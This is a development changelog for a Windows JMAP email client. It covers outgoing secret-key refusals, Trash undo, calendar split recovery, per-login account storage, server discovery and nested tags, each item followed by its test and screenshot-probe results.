### Outgoing key refusals and Trash recovery

- The assistant checks the exact prepared send or draft, including the envelope and text attachments. A configured key produces a composer-only refusal card with no approval button. The check runs again before submitting the prepared message.
- Folder deletion records the expected and original memberships before each Trash batch. After a lost reply, a fresh read confirms which messages moved. Reconnection can finish that check and the transcript offers one Undo for the confirmed moves.
- Composer writing help redacts the accumulated preview and final answer, including keys that span stream chunks.
- Every approval control must fit inside the client area and one monitor. Provider publication refuses JSON numbers that match a configured key, including on replay after switching providers.
- Fetched origin/main at `3b9f75a`, already included in the lane. The final Windows run passed 2,374 unit tests and two integration tests, with 46 ignored. The release built with zero warnings.
- All 62 probes passed across 18 light and dark captures. The launcher placed every mdmail window on an unswitched private Windows desktop before startup, and no probe window took focus. The report and composites are under `../review/img/v34-aisafety/round6/verified/`.


### Attachment checks, uncertain Trash Undo and stable tests

- The Assistant checks literal key bytes in every outgoing attachment and inspects base64 and quoted-printable bodies. Missing, unreadable and over-cap blobs get the composer-only refusal for both Send and Save Draft.
- A lost Trash reply leaves one immediately available Undo with the reviewed membership snapshots. The transcript says “Some of these may not have moved.” Undo checks the current memberships and skips messages still in their original folders.
- Notice tests use a fixed clock and fresh stores. The test process also gets its own data root regardless of PID reuse. The fake writing provider releases each chunk after the test observes the previous preview.
- Fetched origin/main at `3b9f75a`, already included in the lane. The full Windows suite passed 2,375 unit tests and two integration tests, with 46 ignored. The notice and composer suites passed 20 runs each, for 560 test executions. The release built with zero warnings.
- All 56 probes passed across 16 light and dark captures. Every probe window started on an unswitched private desktop, and none took focus. The report and composites are under `../review/img/v34-aisafety/round7/verified/`.

### Retryable Undo and charset-aware attachment inspection

- The transcript retires only Undo entries confirmed by the server. An offline or partial attempt leaves Undo available. A Trash write that may still be in flight keeps its original warning and retry control until the user dismisses the card or closes the panel.
- Send and Save Draft inspect charset-decoded text, including UTF-16 without a byte order mark. Inspection failures and detected keys show distinct composer-only refusals.
- Fetched origin/main at `3b9f75a`. Merging reported the lane was already up to date. The full Windows suite passed 2,378 unit tests and two integration tests, with 46 ignored. The release built with zero warnings.
- All 52 probes passed across 14 light and dark captures. Every probe window launched on an unswitched private desktop, and none took focus. The report and composites are under `../review/img/v34-aisafety/round8/verified/`.

## v34-datasafe

- Calendar journals a successor UID and the intended split under the login’s profile before creating the successor. Recovery checks the UID at sign-in and on a calendar reload. The original is truncated only after the successor is confirmed and under the calendar state precondition. A concurrent edit to the original’s schedule leaves the split pending for review.
- Ordinary event edits keep calendar links unless the calendar is changed. Moves and import links patch individual memberships. Splits with an unchanged schedule carry future extra dates and exclusion rules.
- A preference refresh that disables Tasks submits the open panel’s edits first. Notes remain available in the calendar session until the corresponding write is acknowledged. Reopening a task with a failed write restores its draft for retry.
- Contact updates compare every patch path with the opening card and retry a state mismatch only while those paths still match. vCards preserve the seven address components and escaped delimiters.
- Settings import merges account-keyed maps. Sync persists each last shared value, applies unrelated changes independently, and keeps the state precondition on every retry.
- On loopback Stalwart, Alice recovered a split whose successor already existed, preserved a concurrently added calendar membership and kept the future RDATE, EXDATE and exclusion rule. Alice and Bob’s original calendar and event IDs were restored.
- Windows passed 2,296 unit and two integration tests, with 43 ignored in the full run. The release built with zero warnings. Background light and dark Tasks-off and event editor captures passed all 12 probes. Composites are under `../review/img/v34-datasafe/`.

### Astra recheck

- Split recovery compares the successor’s recurrence schedule with the journal under the CalendarEvent state precondition. A mismatch keeps the journal and displays an Open original button. A missing successor after a completed truncation does not trigger another create.
- Extra dates disable This and following. Splits also refuse exclusion rules that would re-anchor. The other scope options remain available.
- Settings preserves remote values for device-specific keys it skips and defers writes while remote fragments are unavailable or corrupt. Unsent values and merge bases survive account changes, and acknowledgements match the login and edit stamp.
- Unacknowledged task notes follow the login and task across page resets. Editing a contact street keeps the PO box and extended address fields.
- Merged origin/main at `ed5e78f`. Windows passed 2,311 unit and two integration tests, with 44 ignored in the full run. The release built with zero warnings.
- The Alice loopback split check passed and restored Alice and Bob’s calendar and event IDs. All 14 probes passed across eight light and dark background captures, including the disabled split tooltip and Open original action. Composites are under `../review/img/v34-datasafe/round2/`.

### Second Astra recheck

- Calendar discovers interrupted splits from their journals. Finish split previews the cutoff and submits a state-guarded truncation after confirmation. Keep original deletes only a matching successor while the original is intact and keeps a successor edited elsewhere.
- The scope chooser supports simple repeat rules. The server path reads the original again and rejects a date excluded by a rule or override.
- Street edits patch the street component and keep addresses with other components. Late task-note failures restore the last acknowledged baseline on the matching login and expose Retry. Device-only preferences stay out of the settings sync queue.
- Merged origin/main at `1f16055`. Windows passed 2,314 unit and two integration tests, with 44 ignored in the full run. The release built with zero warnings. A fake client interrupted two Alice splits, and both recovery choices passed against local Stalwart. Cleanup restored Alice and Bob’s original calendar and event IDs.
- All 23 probes passed across ten light and dark background captures. Composites are under `../review/img/v34-datasafe/round3/`.

### Third Astra recheck

- Full-only contact addresses survive trimmed-equivalent or empty street edits. A replacement street can replace the original formatted value.
- This and following supports simple daily, weekly, monthly and yearly rules. Plain byDay is limited to frequencies where expansion honors it.
- Each interrupted split has a notice with the original title and cutoff date. Finish split checks the recorded successor before previewing the change. Keep original and Open series target the selected journal.
- Merged origin/main at `48cc71f`. Windows passed 2,330 unit and two integration tests, with 46 ignored in the full run. The release built with zero warnings.
- All eight probes passed across four light and dark background captures. The calendar click-through opened and cleared the second journal, then finished the first. Composites are under `../review/img/v34-datasafe/round4/`.

## v34-mailsafe — concurrent mail and draft writes (2026-12-04)

- Empty Trash and Junk confirm a fixed ID list. Permanent Delete and Empty recheck mailbox memberships and the Email state in each batch, and report skipped messages.
- Conversation Undo records each destination and restores only messages still there. It rereads memberships on a state conflict. Retention checks the account’s current setting, consent and revision before each destroy batch.
- Undo Send keeps the canceled message on the server until Drafts restoration is acknowledged. Retry uses the canceled submission, and a concurrently opened composer stays open.
- Draft replacement carries current memberships and untouched keywords through a guarded create. Attachment fingerprints include the part identities. Recovery writes retry without advancing the content key after a disk error.
- Draft creates and submissions persist an operation ID before writing. An uncertain reply is checked by Message-ID or submission Email ID. Sending stays in a checking state while the outcome is unknown.
- Fault-injection tests cover all eight paths. The loopback Alice and Bob run exercised Empty and permanent Delete, restoration of a canceled send after refusal, and conversation Undo after a second client moved messages. Both accounts matched their starting fixtures afterward.
- Four light and dark background probes cover the Empty confirmation and Undo Send Retry toast. In the background demo, Retry restored the canceled message while the new composer kept its subject and body.

### Astra recheck of 0b2839d

- Permanent deletion carries each confirmed membership set and its deletion reason. The global permanent setting works from any folder and skips messages whose folders changed.
- Ambiguous submission responses retain the operation journal and leave Send in checking. A pre-dispatch failure clears its create journal. A confirmed lost reply retires a previous draft only while its journaled version still matches.
- Recovered edits get a separate draft when the earlier send is confirmed. Undo Send retry belongs to its submission. Restored draft IDs, attachments and subsequent writes stay in the submission account.
- Retention reads the server’s folder roles before every destroy batch. A failed pre-send recovery write leaves the composer editable and requires a fresh write or explicit Send anyway.
- The Retry toast stays available through other notifications. After the oldest pending restore succeeds, Retry advances to the next submission.


### Astra round-three recheck

- Explicit submission refusals show the server error and free Send for a new attempt. Send anyway uses the approved message and schedule without repeating the warnings.
- Recovery preserves the read-receipt flag, tags and sender options. Its fingerprint follows the restored content, and a failed recovery cleanup keeps the journal and reuses the separate draft on retry.

## v34-pin5 — shared toolkit update

- Pin mdshared-ui, mdshared-app and mdshared-text to markdown-shared-rs cc79afc. Settings uses the editable Claude Code model combo and keeps the ID as the field value. In the composer, Enter chooses a highlighted language and a separate Enter submits the field.
- AI Replace snapshots use toolkit undo step IDs. Trimming keeps the state the oldest remaining step can still reach. Typing runs end when a context menu opens or the window loses focus.
- The Copy code preview starts the confirmation delay on the first successful, visible, newly drawn frame. It retries a failed present and checks the Windows input queue timestamp. Calendar import review uses the toolkit scrollbar for thumb dragging and repeating track pages.
- Full Windows tests passed 2,297 unit tests and both integration tests, with 43 ignored. The release built with zero warnings. All 44 probes passed across 12 background captures with isolated profiles and fake providers.
- Light and dark before/after comparisons are in ../review/img/v34-pin5/. The temporary baseline capture build enables the old model menu in the background demo for visual comparison. Background interaction checks covered selecting and typing a language, Replace and Undo, and Copy code preview cancellation.

### Review round 2

- Copy code checks the client-surface sample on two successful, visible present reports and keeps the original Windows event-timestamp checks. Escape and Cancel work while verification is pending. Three failures disable Copy and show a status message. Reopening the preview starts a new attempt.
- Ctrl+S closes model suggestions and saves the text in the field. F4 and Alt+Down open the focused combo. In calendar import review, an outside click dismisses the destination menu before the scrollbar can act.
- Merged origin/main at 48cc71f. Windows passed 2,312 unit tests and both integration tests, with 45 ignored. The release built with zero warnings. All 40 probes passed across eight light and dark background screens. Composites are under ../review/img/v34-pin5/round2/.
- Merged the v34-datasafe update at fce71ba. Merged-build review images are under ../review/img/v34-pin5/round2/datasafe-merge/.

## v34-accounts

- Manage accounts lists the same local logins as the switcher. The current login has Sign out and each other login has Remove. Malformed entries show Needs attention and Sign in again. A malformed startup sign-in opens the local accounts page without attempting a connection.
- The old password form accepted a bare username with an explicit server and the remember step stored the typed username. The browser sign-in could also retain a nonempty bare login hint. Both paths now validate the email and server before saving. When browser sign-in starts without a hint, the returned account must supply a complete address.
- Removal matches the saved username and server including missing fields, deletes its copy of the startup credential when present, and clears attributable local data. If the credential-list write fails, the other sign-ins stay available and removal can be retried. The demo loads synthetic saved-login JSON through an in-memory secrets backend.
- Windows verification passed 2,292 unit tests and two integration tests, with 42 ignored. The release emitted zero warnings. All 16 light and dark mockshot probes passed. Background demo runs verified startup recovery, the sign-in form, and removal of the broken login's settings and caches while preserving the other four logins. Before and after captures are in `../review/img/v34-accounts/`. The pinned toolkit supplies the controls.

### Round 2

- Merged origin/main at ed5e78f into v34-accounts. The assistant controls keep main's metadata-only key check, and the automation demo uses its in-memory credentials for that check.
- An explicit server accepts a Stalwart principal such as mail. A full email address still enables discovery when Server is blank. Password and browser sign-in only produce a saved entry after authentication and a usable JMAP session succeed. The accepted form applies the credential update, including a cleared-password repair.
- Menu sign-out, Settings sign-out and Manage accounts Remove share the draft save-and-wait check. Unsaved recovery copies remain available. Account removal reads both credential records under the refresh lock, preserves the account list when its rewrite fails, and reports an inventory error when either record cannot be verified. Shared cleanup and deferred startup cleanup require a verified empty inventory.
- Verification passed 2,300 unit tests and two integration tests, with 43 ignored, and the release built with zero warnings. All 30 probes passed on eight background light and dark captures. The demo also checked the recovery file through all three blocked actions and verified that unreadable-inventory removal preserved the other account's chat, reminder history and shared files. Review images are in `../review/img/v34-accounts/round2/`.

### Round 3

- Saved credentials use a random login UUID and one keystore entry per login. The atomically published index contains descriptors, generation, and the startup login. Staging and deletion records let startup finish interrupted mutations. A checked read imports the current and legacy lists, verifies each new secret, then publishes the index. The legacy credentials stay as backups.
- Browser authentication uses the JMAP username and reports a change from the hint. Only the current attempt can install the client or persist its credentials. The switcher and background clients route by UUID. Account-level folder, retention and identity preferences use the server and JMAP account ID, so another alias retains its shared settings.
- Recovery drafts, reminder ownership, local assistant notes and chat paths use login UUIDs. Legacy keys with a unique owner are migrated. Ambiguous username-only drafts and notes remain on disk without being attached to a different login. Sign-out blocks new composers during removal and keeps unsaved recovery drafts. Manage accounts reloads credential status after repair.
- Merged origin/main at 1f16055. The full suite passed 2,309 unit tests and two integration tests, with 43 ignored. The release built with zero warnings. All 18 probes passed on four light and dark captures. Background demo automation verified UUID migration, read-only listing, draft blocking during removal, and removal of only the selected login in both themes. Captures are in ../review/img/v34-accounts/round3/. Authentication tests used fixtures.

### Round 4

- The keystore stores the bound descriptor beside each credential. A checked generation marker and a per-change journal rebuild the index and preserve tombstones. The journal rolls back incomplete credential changes and resumes removal cleanup. Legacy startup and list credentials that disagree appear as separate choices. Existing unbound Round 3 credentials require a fresh sign-in to establish their identity. Their UUIDs and local data are retained.
- Authenticated JMAP principals are identified by origin and authentication method. Mailbox grants update the descriptor without changing the UUID. Unremembered and two-factor sign-ins keep the UUID without retaining a credential. OAuth holds a rotated token in memory while a failed save is retried. Background reminders route by login UUID, and retention role changes revoke consent under the account scope used to read it.
- Legacy data migrates from uniquely attributable username variants. Drafts with no provable server stay in the older drafts list with source details, a read-only preview and an explicit destination choice. Recovery removes server-local IDs when assigning one of these drafts to a login.
- Merged origin/main through 3b9f75a. The full suite passed 2,362 unit tests and two integration tests, with 46 ignored. The release built with zero warnings, and all 18 light and dark probes passed. Background automation confirmed the read-only preview, source server, destination choice and unchanged login index. Review images are in ../review/img/v34-accounts/round4/. Authentication and keystore fault injection used fixtures.

### Round 5

- A login UUID follows the normalized JMAP session URL, including its path, the session's principal ID or reported username, and its authentication method. Fresh sign-in only reuses verified logins. Removing a row compares it against the checked inventory and reports a changed row before deleting anything. Remember off keeps a different login's startup selection.
- Validate legacy files before preparing a migration. The keystore commit settles the file changes together. Ambiguous data is kept in Legacy, unassigned, including case and accent collisions. Orphaned drafts and older UUID-shaped usernames are offered for explicit recovery. Offline settings edits are mapped for all attributable owners, including inactive accounts.
- Credential targets are scoped to the profile directory. Existing main credentials keep their Basic authentication name or bind an OAuth hint to the reported principal. OAuth writes a rotated token before discovery continues. Credential blobs near the Windows limit keep the binding separately, and oversized entries remain available for repair. The bounded journal rebuilds the index and replays incomplete removal until profile cleanup completes.
- Fetched origin/main at 3b9f75a, already included in this branch. The full suite passed 2,373 unit tests and two integration tests, with 46 ignored. The release built with zero warnings. All 25 probes passed across seven background captures. The fixture worker was terminated during JMAP discovery after persisting its rotated token. Background checks confirmed the read-only legacy archive and recovery of a draft from a removed login in both themes. Captures are in ../review/img/v34-accounts/round5/.


### Round 6

- The owner chose a fresh start. The account store only opens its v6 journal and index. The previous credential list stays in the keystore. Before UI startup, the backup journal moves the old account files into a dated legacy-backup directory and rolls back a partial move. The sign-in page gives the backup path once. Known device-wide preferences carry forward from the mixed preferences file.
- Calendar subscriptions, reminder history, assistant notes, draft recovery, recent searches, Files preferences and composer style use LoginId. JMAP caches, sender avatars, folder appearance, default senders, settings-sync records and retention use LoginId with the JMAP account ID. Submission and split journal names add the operation or event ID. Bulwark's default-sender key is translated at the wire boundary. Assistant conversations stay in memory and reset on account change.
- The removal journal gates local cleanup on checked credential erasure. Interrupted last-account settings cleanup and unpublished large credential blobs are retried through the profile's keystore journal. Recovery only offers drafts for the verified current login.

### Round 7

- Recovery writes use the view's LoginId. Manage accounts shows drafts belonging to removed logins and can restore their content to a selected verified login. It warns before removing a login with local draft recovery. Restores drop server-specific references.
- Notice histories have one checked file per login. Search and Files actions capture the issuing view's login, and the UI activates their account services once the view changes. Composer style is cleared at account transitions. Shared calendar color sync transfers only the current login's colors, and mutes include LoginId and the JMAP account and mailbox IDs.
- Last-account cleanup uses the committed vault inventory. Removal attempts one bounded settings flush first and preserves pending edits under the removed LoginId. Fresh start excludes per-account preferences and archives known account scope temporary files.

### Round 8

- Account menu, notification, and sign-in transitions check drafts before leaving the current view. An open composer writes its current content to recovery synchronously and stays open. Until the new account's folders are ready only Cancel remains available, and the accepted UI callback installs the credential and account services.
- Sign-out attempts to send pending settings, then asks before discarding changes that failed to sync. Removed logins' pending edits are discarded on confirmation. Folder mutes are device-local. Last-account cleanup clears account-scoped synced data even when sync is off, and corrupt notice history never blocks other cleanup.
- Basic and OAuth logins to the same principal may continue to share calendar colors through the same mailbox. The owner accepted this behavior.
- Restored drafts retain their full local record, including formatting, classification, priority, receipt, sender identity, and attachment metadata. Old server object and blob IDs are kept for reference. Composer style learning only reads caches belonging to the current login.

### Round 9

- Require a successful, well-formed `Mailbox/get` before binding a login. A failed switch keeps the current view, reader, folder tree, and workers. A successful switch clears the mailbox and conversation models, tag counts, reader and search caches, shared folders, and view-owned jobs. Folder choices and confirmations carry the login that created them.
- The outgoing login's reads can finish while a switch is pending, including Contacts and both identity loaders. A committed switch resets view-owned workers before starting the new login's jobs. Mailto and calendar-file/feed IPC and desktop notifications wait until the transition has resolved.
- Edits made while settings sync is blocked are counted for that login at sign-out. Private tags are stored by LoginId, and the wire still carries an array for the one login being synced. Folder mutes stay device-local. A recovered draft keeps its From subaddress and retains unavailable attachment records locally until the replacements are saved or the draft is discarded.

#### LoginId sweep

- `ui/window/assistant_panel.rs` — row identity, connected sources, active login and client validation, notes, tag reads and writes. `assistant_panel/view.rs` — draft navigation and revalidation after loading the original message. `ui/window/composing.rs` — apply an Assistant draft only to its prepared login and account.
- `assistant/tools/extras.rs` — current filters and vacation use the pinned login. `assistant/tools/jmap.rs` — raw JMAP, capabilities, and blob reads select by LoginId. `assistant/tools/mail.rs` — login registry, search, folder list, per-login tag definitions, and Copy destination. `assistant/tools/folders.rs` — root folder creation uses the selected LoginId.
- `ui/window.rs` and `dock.rs` — remove the ambiguous session username field, route read-restore writes by LoginId, and bind demo rows and draft recovery by fixture LoginId. `overlays.rs` and `palette.rs` — account commands carry LoginId with a separate label. `system.rs`, `copy_account.rs` and `reminders.rs` — notification, reminder, and Copy fixtures use LoginId; remove the old reminder-owner helper. `list_head.rs`, `folder_menu.rs` and `shared_mail_view.rs` — shared mailbox checks and refresh. `contacts_view.rs` — contact activity message IDs. `reader_actions.rs`, `reading.rs` and `undoing.rs` — row routing, reader identity client, mutations and Undo.
- `contacts.rs` — photo-cache key. `unified.rs` — active pool registration and client-to-login lookup. `writeq.rs` — serialized write lane. `app.rs` and `restore.rs` — retry the exact saved UUID. `security.rs` and `trustbook.rs` — remove the username/server credential and sole-login fallbacks. `oauth.rs` — remove the unused credential inventory reader behind the fallback.
- `tags.rs`, `mail.rs`, `settings_sync.rs`, `signout.rs`, `ui/reader_pane.rs`, `settings.rs` and the reader and Assistant callers above — tag storage, counts, rendering, backup and import, sync and cleanup use the issuing login. Mail addresses remain in sender and recipient matching, and the Bulwark account key remains at the settings-sync wire boundary. Unified grouping compares full normalized session paths and JMAP account IDs when deduplicating a shared mailbox reached by several logins.

#### Async callback sweep

- `window.rs` — sender identities, quota, mail list paging and reload, reader hydration, push and PIM catch-up. `contacts_view.rs` — books, cards, activity, photo, and edit jobs. `composing.rs` and `dock.rs` — composer identity, attachment, load, save and send jobs.
- `calendar_view.rs` — calendar loads, imports, and feeds. `files_view.rs` and `files_preview.rs` — lists, transfers, uploads, attachment jobs, previews and thumbnails. `admin_view.rs`, `settings_view.rs` and `shared_mail_view.rs` — page loads, settings jobs, and shared mailbox refresh.
- `copy_account.rs`, `folder_menu.rs`, `list_head.rs`, `mail_transfer.rs`, `overlays.rs`, `preload.rs`, `reader_actions.rs`, `reading.rs`, `searching.rs`, `system.rs`, `thread_web.rs` and `undoing.rs` — callbacks keep the view or request that launched them. Once a new login commits, the discarded view's busy flags and request owners have already been cleared.

### Round 10

- Confirmed saves remove the local recovery record. Missing attachment names and sizes are kept in the server draft's private header and are read when reopening it. Old saved recovery records are excluded from recovery. Deleting a saved draft in webmail removes the copy and its attachment metadata together.
- Startup retries unreadable keystore entries using the existing backoff and the exact saved UUID. Exhaustion opens the sign-in form with Try again. A confirmed missing UUID ends the attempt with an error.
- Attachment transfer checks the two LoginIds. A notice pull finished by a previous client reschedules its queued refresh when the current client owns the same state key. Tray launches share the external-command queue and open on the account that remains after success or failure.

### Round 11

- A confirmed save whose recovery record cannot be deleted records the server draft ID alongside the local recovery file. The mark identifies the saved revision, so recovery skips it immediately, and startup retries deleting them without touching unsaved records.
- Tray Open and Quit apply immediately, including when a hidden sign-in form has a mailto waiting. New Message and Check Mail still wait for the account transition.
- Draft saves compute missing attachment metadata from the files present in that revision. The warning clears only after the server confirms a save with the replacement, and removing it before saving keeps the original warning.

## v34-crossacct

- Post-export mail actions retain the exported reader row’s LoginId, JMAP account and message ID. Masked senders stay within the current login and account, and the read-receipt guard uses the resolved login, account and email ID in all views.
- A switch with an edited contact or event offers Save, Discard and Cancel. Save uses the outgoing editor’s normal write and waits for confirmation. A rejected push session uses the switch’s synchronous composer recovery path before dropping the view.
- Basic and OAuth logins to the same principal may share tags through settings sync. The owner accepted this behavior, as with shared calendar colors.
- Windows passed 2,405 unit tests and two integration tests, with 46 ignored. The release built with zero warnings. All 44 probes passed across ten private-desktop captures. Both themes passed the notification-switch checks and push rejection recovery using fixture profiles. Comparisons are in `../review/img/v34-crossacct/`.

## v34-discover

- A blank Server field looks up the email domain's JMAP SRV records on Windows. It tries their HTTPS targets and ports by priority and weight, then tries the domain, mail subdomain and jmap subdomain. Each HTTPS probe gets a two-second deadline and uses the existing same-origin redirect rule.
- The form debounces address edits, ignores outdated lookups, and shows the winning address in the editable Server field. Password and browser sign-in share discovery and wait for the discovered address to be presented. An explicit server goes directly to sign-in. If all candidates fail, the form asks for a server address.
- Tests use a fake resolver, a fake prober and a Windows DNS record fixture. The private-desktop sign-in mockups use a demo server and an isolated profile. Review images are under `../review/img/v34-discover/`.
- Windows passed 2,407 unit tests and both integration tests, with 46 ignored. The release built with zero warnings. All four light and dark mockshot probes passed. Background interaction also verified that editing the email preserves a typed server and that the form shows discovery after tray reopen.
- Merged origin/main at `4fafcc2`. The merged Windows run passed 2,411 unit tests and both integration tests, with 46 ignored. The release built with zero warnings. All four light and dark sign-in probes passed on the private desktop. Review images are under `../review/img/v34-discover/merge-4fafcc2/`.

## v34-alsome

- Account & addresses has a My other addresses list with Add, Remove, and plain email validation. Preferences are keyed by LoginId. The wire format and settings backup carry only the selected login's list. Pending edits follow that login, and account removal clears its local list.
- Reply and Reply all recognize the addresses as the user. Reader labels, quick rules, and composer greetings use them for matching. From choices come from JMAP identities and the existing manual controls. Automatic Delivered-To and catch-all From selection skip an address from this list unless it is already a sending identity. Organization-domain warnings and calendar sending identities still use the login and JMAP identities.
- Windows passed 2,414 unit tests and both integration tests, with 46 ignored. The release built with zero warnings. All six private-desktop probes passed across both themes. Demo interaction exercised invalid input, Add, and Remove. Review images are in `../review/img/v34-alsome/`.

## v34-archive — personal Stalwart accounts

- The archive starts at `4f58f5c`. Group commits and restoration steps are listed in [docs/ARCHIVE.md](docs/ARCHIVE.md). Existing server objects were left in place.
- Retain settings sync, LoginId ownership and the recovery and send safeguards for saved drafts. The rich composer, formatted drafts and signature editor stay in scope.
- Mark unstarted work and archived parity rows `deferred`. Track outgoing phishing reports separately from the warning and link blocking kept for marked messages.
- The full offline suite passed 2,252 unit tests and two integration tests, with 43 ignored. The release built with zero warnings. The privacy and parity checks passed, with 53 deferred parity rows.
- The tagged baseline passed 264 probes across 46 screens, including the supplemental captures. The release passed 232 probes across 42 light and dark screens. Every app window ran on an unswitched private desktop. See `../review/img/v34-archive/` for both sets.
- Merged main at `ca55834`. Kept sign-in discovery and the cross-account protections for read receipts, masked senders, post-export actions, editor saves and rejected-session draft recovery. The owner confirmed that only outbound phishing reporting is archived. Marked messages still show a warning and block links.
- After the merge, Windows passed 2,262 unit tests and both integration tests, with 43 ignored. The release built without warnings, and the privacy and parity checks passed.
- All 236 probes across 44 light and dark captures passed on the unswitched private desktop. Contact Save and Cancel, Calendar Save, Discard and Cancel, and rejected-session draft recovery also passed in both themes. Captures are in `../review/img/v34-archive/after-merge-ca55834/`.
- The archive review follow-up protects contact-group references during duplicate merges, retains the split occurrence’s exception when editing a recurring event, and verifies the Assistant’s destination before asking for approval. All mail refreshes the current settings tab. Older backups can skip retired keys, and a pending retired setting remains in its original login’s sync journal until acknowledged.
- Merged `f844c26` and kept My other addresses scoped to the login. The release’s offline suite passed 2,271 unit tests and two integration tests, with 43 ignored.
- The release built without warnings and passed privacy and parity validation with 53 deferred rows. All 162 probes passed across 20 light and dark captures on the unswitched private desktop, including the All mail Show/Hide regression and My other addresses. Captures are in `../review/img/v34-archive/after-merge-f844c26/`.

## v35-nestedtags — Show tags as a tree (2026-12-04)

- Review follow-up: creation uses the selected messages’ login and is hidden for mixed owners; nesting resolves parent labels, rejects empty id levels, and shows full paths in flat lists. Leaving Settings refreshes the tree after a rename, heading selection is visible, and deletion explains retained keywords. Merged origin/main df1c8c3. The full Windows suite passed 2,291 unit tests and two integration tests (44 ignored); the release built without warnings. All 38 lane probes passed in both themes on private desktops. Review images: `../review/img/v35-nestedtags/review-fixes/`.

- Settings > Folders > Email tags has a "Show tags as a tree" switch (parity S-nestedTags; Bulwark's Email tags > Nested tags). The row was in the extracted schema but never drawn: the server's folder rows replace the schema's page for "organize", so the tag rows (the "Email tags" section and the switch) are carried over at the page's top, and the offline page keeps them above its note. The value is the synced preference `nestedTags` (settings sync and backup already carried it).
- On, the sidebar's Tags section is the tree the tags' ids describe (Bulwark `buildKeywordTree` in `lib/keyword-nesting.ts`): `work/clients` sits under `work`, the user's order holds within a level, and a level with no tag of its own is a heading row rather than a repeated path in the name. Off, the list is flat as before. The tree is built by `tags::rows` (paths, missing parents, order) and handed to the sidebar's outline by `mail::tag_rows` / `ui::folder_tree`, so parents fold like folders (the outline owns the collapsed set; `TAG_FOLDED` is gone), the chevron and a double click fold a row, Left/Right/Enter work, and a tag that gains children opens.
- A parent that is itself a tag is selectable and droppable as before; a heading (`Key::TagGroup`) is not: a press folds it, it has no colour dot, it never becomes the drop target, and it is left out of the folded strip (its tags are in it, each its own button). Colours, counts, the tag menus (rename, colour, delete), the tag picker and drag-to-tag (a drop on a tag row tags; a tag all the messages have is removed) work in both modes.
- Tags are managed where they live: Settings > Folders > Email tags lists them in the user's order, each with its name (a field: rename keeps the id and the place), its colour from the palette, and Delete, which asks and says it leaves the list only (no message is changed on the server; a tag with tags under it is refused until those go). Under them, New tag takes a name (a slash nests it: Work/Clients under Work, a level with no tag of its own a heading) and a colour, then Create; names are unique at their level without case, empty and blank levels are refused, and a refusal keeps what was typed. The tag picker's "New tag…" (was "Create tag") opens the same name field as a card over the mail, makes the tag in the next palette colour and puts it on the messages the picker was opened for (Bulwark's tag picker, MAIL-31).
- Tags are stored per login as Bulwark's `emailKeywords` (LoginId-scoped, so a page open on one account never writes another's) and settings sync and backup carry the list. `tags::add_path`, `save_for`, `colour_label` and `next_colour` hold the rules; tests read create/nested/duplicate/rename/delete/per-login storage, the page's rows and edits, the card's name, and the synced and backed-up list.
- Probes: `settings-folders-tags{,-dark}.toml` on the new `settings-folders-tags.html` (the six mockup tags: name field, colour, Delete, New tag rows) and `mail-tag-new{,-dark}.toml` on `mail-tag-new.html` (the picker's "New tag…" row above Manage tags).
- Drawing: flat mode keeps the mockups' rows (dot at 18, name at 36); nested mode gives every tag row the folder rows' chevron gutter and 18 px indent, so dots line up per level. Probes: `docs/mockups/probes/shell-sidebar-tags-{flat,tree}{,-dark}.toml` on the new `docs/mockups/shell-sidebar-tags-{flat,tree}.html` (dark and light, 1280x900, mockup demo). The mockup demo's nested tag set (`demo_mock::TAGS_NESTED`) comes from the automation command `tags nested`, so the screenshots do not disturb the other screens' flat tags.
- Windows passed 2,277 unit tests and both integration tests, with 44 ignored. The release built with zero warnings and the privacy check passed. All 38 probes (the sidebar's 20, the settings rows' 12 and the picker's 6, both themes) passed on unswitched private desktops, and mdmail never came to the front. Review images: `../review/img/v35-nestedtags/` (settings switch off/on light, on dark; sidebar flat and tree light/dark; a parent tag selected; a heading folded) and `tag-management/` (the tag rows and the picker's New tag row light and dark, the card, its refusal, and the tag it made on the message).
- Merged `42f4be7` (v35-fontpass). The sidebar's section headings now draw at `m.text_secondary`, the tag rows kept their geometry: the merged run passed 2,273 unit tests and both integration tests with 44 ignored, the release built without warnings, the privacy check passed and all 20 probes passed on both themes.
## v34-htmlcard

- The six-page conversation pool previously cleared a card's HTML flag when full, excluding that open card from all later allocation passes. Stalwart returned the nested HTML and CID in the single-message and 2-, 4-, and 8-message fixtures. The overflow card in the eight-message conversation displayed the sender's Outlook plain-text signature even after a page freed up.
- Expanded cards stay eligible while prepared HTML is available. A released WebView can now go to a waiting card, and the reader and cards use text converted from the HTML when a WebView is unavailable. The Reading preference for explicitly selecting plain text still applies.
- `cargo test live_outlook_html_cards -- --ignored --nocapture` exercises the actual reader-fetch path against loopback. With `MDMAIL_LIVE_OUT` set to an existing directory it exports the four thread sizes for `tools/mockshot/htmlcard_probe.py` to replay on an unswitched private desktop. The pinned toolkit supplies the WebView and capture APIs.
- Windows passed 2,411 unit tests and both integration tests with 47 ignored. The explicit loopback test passed and removed all 15 fixture messages. The release built with zero warnings. The release passed 12 mockshot probes and replayed all four fixture sizes in both themes, including the fallback and automatic promotion. Review comparisons are in `../review/img/v34-htmlcard/`.
- Merged `97a5751`. Windows passed 2,271 unit tests and both integration tests with 44 ignored. The Outlook fixture passed against loopback and restored both account inventories. The warning-free release passed all 12 mockshot probes and all eight private-desktop reader and card scenarios. Captures are in `../review/img/v34-htmlcard/merge-97a5751/`.

## v35-docs — GAPS and ROADMAP after the archive, deterministic nested-quote test

- GAPS.md now lists only what is open for one owner: rich composer with rich paste and the visual signature editor (waits for the toolkit IME part), the AI panel's rich transcript (toolkit K-sel), Explorer drag and drop (G-102), menu and focus adoption (T-003, T-005, T-007), the Windows IME hand check (G-091), the polish font pass and packaging and updater. Archived and deferred groups point at [docs/ARCHIVE.md](docs/ARCHIVE.md); a short "Check" section keeps the few 2026-11-24 notes that were never verified.
- ROADMAP.md's status lines say the same: parity counts after the archive (232 done, 16 partial, 53 deferred, 60 wont-do of 361), a six-item list before the polish pass, and the archive pointer in place of the team features.
- `ui::composer::interop_tests::deeply_nested_quotes_cost_a_bounded_work_and_size` (was `..._bounded_time_and_size`) no longer measures wall-clock time. The `rte::work` counter, compiled only for tests, counts one step per item the parsing loops look at (`tokenize`, `html_text_nested`, `quote_end`, `quote_html`, `import_with_quotes`), and the test bounds the steps by input size, plus an output-size bound. What it guards is unchanged: no stack overflow, the quote depth cap, balanced blockquote tags, bounded text and no quadratic pass over 740 KB of nested quotes.
- Ran the test 20 times in a row: 20 passes, 0.12-0.13 s each.
